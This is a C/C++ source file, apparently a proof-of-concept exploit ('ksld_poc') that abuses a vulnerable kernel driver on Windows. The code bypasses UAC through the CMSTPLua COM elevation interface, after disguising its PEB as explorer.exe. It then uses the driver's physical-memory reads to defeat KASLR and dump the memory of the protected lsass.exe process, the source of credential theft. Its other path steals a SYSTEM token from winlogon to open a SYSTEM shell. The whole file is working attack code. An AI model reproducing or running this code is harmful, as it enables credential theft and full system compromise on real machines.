// Find a PID by image name using CreateToolhelp32Snapshot (no kernel access needed).
static DWORD find_pid_snapshot(const char* name) {
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return 0;
    PROCESSENTRY32 pe = {}; pe.dwSize = sizeof(pe);
    DWORD pid = 0;
    if (Process32First(snap, &pe)) {
        do {
            if (_stricmp(pe.szExeFile, name) == 0) { pid = pe.th32ProcessID; break; }
        } while (Process32Next(snap, &pe));
    }
    CloseHandle(snap);
    return pid;
}

static void dump_lsass(uint64_t ntos_base, const wchar_t* out_path) {
    // Primary path: user-mode handle trick to get EPROCESS address.
    // Bypasses the PA > 4GB EPROCESS-walk failure (psip is at 4.4 GB physical).
    DWORD lsass_pid = find_pid_snapshot("lsass.exe");
    if (!lsass_pid) { logf("lsass.exe not found in snapshot\n"); return; }
    logf("lsass pid (snapshot)=%lu\n", lsass_pid);

    uint64_t lsass_ep = get_eprocess_from_handle(lsass_pid);
    if (!lsass_ep) {
        // Fallback: kernel EPROCESS walk (may fail when PA > 4 GB)
        logf("handle trick failed, trying kernel walk\n");
        lsass_pid = find_named_process(ntos_base, "lsass.exe", &lsass_ep);
        if (!lsass_pid || !lsass_ep) { logf("lsass.exe kernel walk also failed\n"); return; }
    }
    logf("lsass ep=0x%016llX\n", (unsigned long long)lsass_ep);

    // DirectoryTableBase is at EPROCESS+0x28 — physical address of lsass's PML4.
    // Try physical read first (works if EPROCESS PA < 4 GB), then virtual.
    uint64_t dtb = 0;
    {
        uint64_t ep_pa = virt_to_phys(g_kernel_cr3, lsass_ep);
        logf("lsass ep_PA=0x%llX\n", (unsigned long long)ep_pa);
        if (ep_pa && (ep_pa >> 32) == 0) {
            // PA < 4 GB: physical read works
            uint8_t tmp[16]; SecureZeroMemory(tmp, sizeof(tmp));
            DWORD r = 0;
            KslReadIn in = { 12, 0, ep_pa + 0x28, 16, 1, 0 };
            DeviceIoControl(g_dev, IOCTL_KSLD, &in, 32, tmp, 16, &r, nullptr);
            memcpy(&dtb, tmp, 8);
            logf("lsass DTB (phys, r=%u): 0x%016llX\n", r, (unsigned long long)dtb);
        }
        if (!dtb) {
            dtb = ksld_virt_read_u64_safe(lsass_ep + 0x28);
            logf("lsass DTB (virt_safe): 0x%016llX\n", (unsigned long long)dtb);
        }
    }
    if (!dtb) { logf("DTB read failed\n"); return; }

    // PPL allows PROCESS_QUERY_LIMITED_INFORMATION even from non-PPL callers.
    // VirtualQueryEx works with this access level on Windows 8.1+ for MemoryBasicInformation.
    // We use it only for VA layout — actual reads go through the physical path.
    HANDLE hProc = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, lsass_pid);
    if (!hProc) { logf("OpenProcess(QUERY_LIMITED) failed: %lu\n", GetLastError()); return; }

    HANDLE hFile = CreateFileW(out_path, GENERIC_WRITE, 0, nullptr,
                               CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (hFile == INVALID_HANDLE_VALUE) {
        logf("CreateFileW failed: %lu\n", GetLastError());
        CloseHandle(hProc); return;
    }

    // Write header with placeholder region count
    DWORD w = 0;
    uint8_t hdr[16] = { 'K','L','S','D', 1,0,0,0, 0,0,0,0, 0,0,0,0 };
    WriteFile(hFile, hdr, 16, &w, nullptr);

    uint32_t region_count = 0;
    MEMORY_BASIC_INFORMATION mbi = {};
    uint64_t addr = 0;

    while (VirtualQueryEx(hProc, (LPCVOID)addr, &mbi, sizeof(mbi)) == sizeof(mbi)) {
        uint64_t base = (uint64_t)(uintptr_t)mbi.BaseAddress;
        uint64_t rgsz = (uint64_t)mbi.RegionSize;

        if (mbi.State == MEM_COMMIT &&
            mbi.Protect != PAGE_NOACCESS &&
            !(mbi.Protect & PAGE_GUARD)) {

            WriteFile(hFile, &base, 8, &w, nullptr);
            WriteFile(hFile, &rgsz, 8, &w, nullptr);

            uint64_t pages_ok = 0, pages_fail = 0;
            for (uint64_t off = 0; off < rgsz; off += 0x1000) {
                uint8_t page[0x1000] = {};
                uint64_t pa = virt_to_phys(dtb, base + off);
                if (pa && !(pa >> 32) && ksld_phys_read(pa, page, 0x1000)) pages_ok++;
                else pages_fail++;
                WriteFile(hFile, page, 0x1000, &w, nullptr);
            }

            logf("  [%u] 0x%016llX size=0x%llX ok=%llu fail=%llu\n",
                 region_count, (unsigned long long)base, (unsigned long long)rgsz,
                 (unsigned long long)pages_ok, (unsigned long long)pages_fail);
            region_count++;
        }

        addr = base + rgsz;
        if (addr <= base) break;
    }

    // Patch region count into header at offset 8
    SetFilePointer(hFile, 8, nullptr, FILE_BEGIN);
    WriteFile(hFile, &region_count, 4, &w, nullptr);

    logf("dump complete: %u regions → %ls\n", region_count, out_path);
    CloseHandle(hFile);

    // Collect module list by walking lsass PEB LDR via physical reads.
    // GetMappedFileNameW requires PROCESS_VM_READ which PPL blocks; NtQueryInformationProcess
    // ProcessBasicInformation works with PROCESS_QUERY_LIMITED_INFORMATION.
    {
        typedef NTSTATUS(NTAPI* FnNtQIP)(HANDLE, PROCESSINFOCLASS, PVOID, ULONG, PULONG);
        auto NtQIP = (FnNtQIP)GetProcAddress(GetModuleHandleW(L"ntdll"), "NtQueryInformationProcess");

        // Helper: VA in lsass address space -> physical read (using lsass DTB).
        // Returns 0 if VA is unmapped or PA > 4 GB (driver truncates PA to 32 bits).
        auto lrd = [dtb](uint64_t va) -> uint64_t {
            if (!va) return 0;
            uint64_t pa = virt_to_phys(dtb, va);
            if (!pa || (pa >> 32)) return 0;
            return ksld_phys_read_u64(pa);
        };

        PROCESS_BASIC_INFORMATION pbi = {};
        ULONG retlen = 0;
        if (NtQIP && NT_SUCCESS(NtQIP(hProc, ProcessBasicInformation, &pbi, sizeof(pbi), &retlen))
            && pbi.PebBaseAddress)
        {
            uint64_t peb_va = (uint64_t)(uintptr_t)pbi.PebBaseAddress;
            uint64_t ldr_va = lrd(peb_va + 0x18);  // PEB+0x18 = Ldr
            logf("PEB=0x%llX LDR=0x%llX\n", (unsigned long long)peb_va, (unsigned long long)ldr_va);

            if (ldr_va) {
                wchar_t mods_path[MAX_PATH];
                wcscpy_s(mods_path, out_path);
                wcscat_s(mods_path, L".mods");
                HANDLE hMods = CreateFileW(mods_path, GENERIC_WRITE, 0, nullptr,
                                           CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr);
                if (hMods != INVALID_HANDLE_VALUE) {
                    // Walk InLoadOrderModuleList (LDR+0x10)
                    uint64_t list_head = ldr_va + 0x10;
                    uint64_t entry     = lrd(list_head);
                    int mod_count = 0;

                    while (entry && entry != list_head && mod_count < 512) {
                        // LDR_DATA_TABLE_ENTRY (x64 Win10/11):
                        // +0x30: DllBase (PVOID)
                        // +0x40: SizeOfImage (ULONG, 4 bytes)
                        // +0x58: BaseDllName.Length (USHORT)
                        // +0x60: BaseDllName.Buffer (PWSTR)
                        uint64_t dll_base  = lrd(entry + 0x30);
                        uint32_t img_size  = (uint32_t)(lrd(entry + 0x40) & 0xFFFFFFFF);
                        uint16_t name_len  = (uint16_t)(lrd(entry + 0x58) & 0xFFFF);
                        uint64_t name_buf  = lrd(entry + 0x60);

                        if (dll_base && img_size && name_len >= 2 && name_len <= 512 && name_buf) {
                            uint64_t nbuf_pa = virt_to_phys(dtb, name_buf);
                            if (nbuf_pa && !(nbuf_pa >> 32)) {
                                uint32_t to_read = (name_len + 1u) & ~1u;
                                if (to_read > 510) to_read = 510;
                                uint8_t nraw[512]; SecureZeroMemory(nraw, sizeof(nraw));
                                DWORD r = 0;
                                KslReadIn kin = { 12, 0, nbuf_pa, to_read, 1, 0 };
                                DeviceIoControl(g_dev, IOCTL_KSLD, &kin, 32, nraw, to_read, &r, nullptr);
                                if (r >= 2) {
                                    wchar_t wn[256] = {};
                                    memcpy(wn, nraw, to_read < 510 ? to_read : 510);
                                    char u8[512] = {};
                                    WideCharToMultiByte(CP_UTF8, 0, wn, -1, u8, sizeof(u8), nullptr, nullptr);
                                    if (u8[0]) {
                                        char line[1024]; DWORD w2 = 0;
                                        int n = snprintf(line, sizeof(line), "%016llX %08X %s\n",
                                            (unsigned long long)dll_base, img_size, u8);
                                        WriteFile(hMods, line, n, &w2, nullptr);
                                        logf("  mod: %s @ 0x%llX\n", u8, (unsigned long long)dll_base);
                                        mod_count++;
                                    }
                                }
                            }
                        }
                        uint64_t next = lrd(entry);
                        if (!next || next == entry) break;
                        entry = next;
                    }
                    CloseHandle(hMods);
                    logf("modules: %d written to %ls\n", mod_count, mods_path);
                }
            }
        }
    }
    CloseHandle(hProc);
}

typedef struct ICMLuaUtil ICMLuaUtil;
typedef struct ICMLuaUtilVtbl {
    BEGIN_INTERFACE
    HRESULT(STDMETHODCALLTYPE* QueryInterface)(ICMLuaUtil*, REFIID, void**);
    ULONG  (STDMETHODCALLTYPE* AddRef)(ICMLuaUtil*);
    ULONG  (STDMETHODCALLTYPE* Release)(ICMLuaUtil*);
    HRESULT(STDMETHODCALLTYPE* M1)(ICMLuaUtil*);
    HRESULT(STDMETHODCALLTYPE* M2)(ICMLuaUtil*);
    HRESULT(STDMETHODCALLTYPE* M3)(ICMLuaUtil*);
    HRESULT(STDMETHODCALLTYPE* M4)(ICMLuaUtil*);
    HRESULT(STDMETHODCALLTYPE* M5)(ICMLuaUtil*);
    HRESULT(STDMETHODCALLTYPE* M6)(ICMLuaUtil*);
    HRESULT(STDMETHODCALLTYPE* ShellExec)(ICMLuaUtil*, LPCWSTR, LPCWSTR, LPCWSTR, ULONG, ULONG);
    END_INTERFACE
} ICMLuaUtilVtbl;
struct ICMLuaUtil { ICMLuaUtilVtbl* lpVtbl; };

typedef void   (WINAPI* FnEnterCS)(PRTL_CRITICAL_SECTION);
typedef void   (WINAPI* FnLeaveCS)(PRTL_CRITICAL_SECTION);
typedef void   (WINAPI* FnInitUS)(PUNICODE_STRING, PCWSTR);
typedef struct { ULONG L; BOOLEAN I; HANDLE S; LIST_ENTRY a, b, c; } MY_LDR;
typedef struct {
    BYTE r1[16]; PVOID r2[10];
    UNICODE_STRING ImagePathName, CommandLine;
} MY_PARAMS;
typedef struct {
    BOOLEAN b0, b1, b2, b3; HANDLE M; PVOID B;
    MY_LDR* Ldr; MY_PARAMS* P; PVOID sd, ph;
    PRTL_CRITICAL_SECTION Lock;
} MY_PEB;
typedef struct {
    LIST_ENTRY a, b, c; PVOID Base, Entry;
    ULONG Sz; UNICODE_STRING F, B2;
} MY_LDR_ENTRY;

static bool patch_peb() {
    HMODULE nt = GetModuleHandleW(L"ntdll.dll");
    auto ec = (FnEnterCS)GetProcAddress(nt, "RtlEnterCriticalSection");
    auto lc = (FnLeaveCS)GetProcAddress(nt, "RtlLeaveCriticalSection");
    auto iu = (FnInitUS)GetProcAddress(nt, "RtlInitUnicodeString");
    if (!ec || !lc || !iu) return false;
    WCHAR expl[MAX_PATH], self[MAX_PATH];
    GetWindowsDirectoryW(expl, MAX_PATH);
    wcscat_s(expl, L"\\explorer.exe");
    GetModuleFileNameW(NULL, self, MAX_PATH);
    MY_PEB* peb = (MY_PEB*)__readgsqword(0x60);
    ec(peb->Lock);
    iu(&peb->P->ImagePathName, expl);
    iu(&peb->P->CommandLine, expl);
    MY_LDR_ENTRY* e = (MY_LDR_ENTRY*)peb->Ldr->a.Flink;
    MY_LDR_ENTRY* h = e;
    do {
        if (_wcsicmp(self, e->F.Buffer) == 0) { iu(&e->F, expl); iu(&e->B2, expl); break; }
        e = (MY_LDR_ENTRY*)e->a.Flink;
    } while (e != h);
    lc(peb->Lock);
    return true;
}

static bool is_elevated() {
    HANDLE tok; BOOL elev = FALSE;
    if (OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &tok)) {
        TOKEN_ELEVATION e = {}; DWORD n;
        if (GetTokenInformation(tok, TokenElevation, &e, sizeof(e), &n)) elev = e.TokenIsElevated;
        CloseHandle(tok);
    }
    return elev != FALSE;
}

static bool elevate_cmd(LPCWSTR args) {
    IID iid;
    IIDFromString(L"{6EDD6D74-C007-4E75-B76A-E5740995E24C}", &iid);
    BIND_OPTS3 bo = {}; bo.cbStruct = sizeof(bo); bo.dwClassContext = CLSCTX_LOCAL_SERVER;
    CoInitialize(NULL);
    ICMLuaUtil* u = NULL;
    HRESULT hr = CoGetObject(
        L"Elevation:Administrator!new:{3E5FC7F9-9A51-4367-9063-A120244FBEC7}",
        (BIND_OPTS*)&bo, iid, (void**)&u);
    if (FAILED(hr)) { CoUninitialize(); return false; }
    hr = u->lpVtbl->ShellExec(u, L"C:\\Windows\\System32\\cmd.exe", args, NULL, 0, SW_HIDE);
    u->lpVtbl->Release(u);
    CoUninitialize();
    return SUCCEEDED(hr);
}

static bool bootstrap(const wchar_t* extra_args) {
    WCHAR self[MAX_PATH] = {}; GetModuleFileNameW(nullptr, self, MAX_PATH);
    if (!patch_peb()) return false;
    WCHAR cmd[4096];
    swprintf_s(cmd,
        L"/c mkdir C:\\byovd-test 2>nul"
        L" & copy /y \"%ls\" C:\\byovd-test\\ksld_poc.exe"
        L" & C:\\byovd-test\\ksld_poc.exe%ls",
        self, extra_args ? extra_args : L"");
    return elevate_cmd(cmd);
}

int wmain(int argc, wchar_t* argv[]) {
    bool do_dump = false;
    wchar_t dump_path[MAX_PATH] = L"C:\\lsass.klsd";

    for (int i = 1; i < argc; i++) {
        if (_wcsicmp(argv[i], L"--dump") == 0) {
            do_dump = true;
            if (i + 1 < argc) wcscpy_s(dump_path, argv[++i]);
        }
    }

    if (!is_elevated()) {
        printf("not elevated, CMSTPLua bootstrap\n");
        wchar_t extra[MAX_PATH + 32] = {};
        if (do_dump) swprintf_s(extra, L" --dump \"%ls\"", dump_path);
        bootstrap(extra[0] ? extra : nullptr);
        Sleep(6000);
        return 0;
    }

    g_log = fopen("C:\\ksld_poc_log.txt", "w");
    logf("ksld_poc started\n");
    enable_priv(L"SeDebugPrivilege");

    wchar_t orig_allowed[MAX_PATH]={}, orig_imgpath[MAX_PATH]={};
    if (!setup_driver(orig_allowed, MAX_PATH, orig_imgpath, MAX_PATH)) {
        logf("setup_driver failed\n"); return 1;
    }

    g_dev = CreateFileW(DEVICE_PATH, GENERIC_READ|GENERIC_WRITE, 0, nullptr, OPEN_EXISTING, 0, nullptr);
    if (g_dev == INVALID_HANDLE_VALUE) {
        logf("CreateFileW failed: %lu\n", GetLastError()); return 1;
    }
    logf("\\\\.\\KslD opened\n");

    uint64_t ntos = get_ntos_base_via_idt();
    if (!ntos) { logf("KASLR bypass failed\n"); CloseHandle(g_dev); return 1; }
    logf("ntos_base: 0x%016llX\n", (unsigned long long)ntos);

    if (do_dump) {
        dump_lsass(ntos, dump_path);
        CloseHandle(g_dev); g_dev = INVALID_HANDLE_VALUE;
        restore_driver(orig_allowed, orig_imgpath);
        logf("done\n");
        if (g_log) { fclose(g_log); g_log = nullptr; }
        return 0;
    }

    DWORD winlogon_pid = find_winlogon_pid(ntos);
    logf("winlogon_pid: %lu%s\n", winlogon_pid, winlogon_pid ? "" : " (fallback to snapshot)");

    CloseHandle(g_dev); g_dev = INVALID_HANDLE_VALUE;
    restore_driver(orig_allowed, orig_imgpath);

    HANDLE hTok = get_system_token(winlogon_pid);
    if (!hTok) { logf("get_system_token failed\n"); return 1; }

    STARTUPINFOW si = {}; si.cb = sizeof(si);
    si.lpDesktop = const_cast<wchar_t*>(L"WinSta0\\Default");
    PROCESS_INFORMATION pi = {};
    wchar_t cmd[] = L"cmd.exe /K whoami";
    if (!CreateProcessWithTokenW(hTok, 0, nullptr, cmd, CREATE_NEW_CONSOLE, nullptr, nullptr, &si, &pi)) {
        logf("CreateProcessWithTokenW failed: %lu\n", GetLastError());
        CloseHandle(hTok); return 1;
    }
    logf("SYSTEM shell pid: %lu\n", pi.dwProcessId);
    CloseHandle(pi.hProcess); CloseHandle(pi.hThread); CloseHandle(hTok);
    logf("done\n");
    return 0;
}
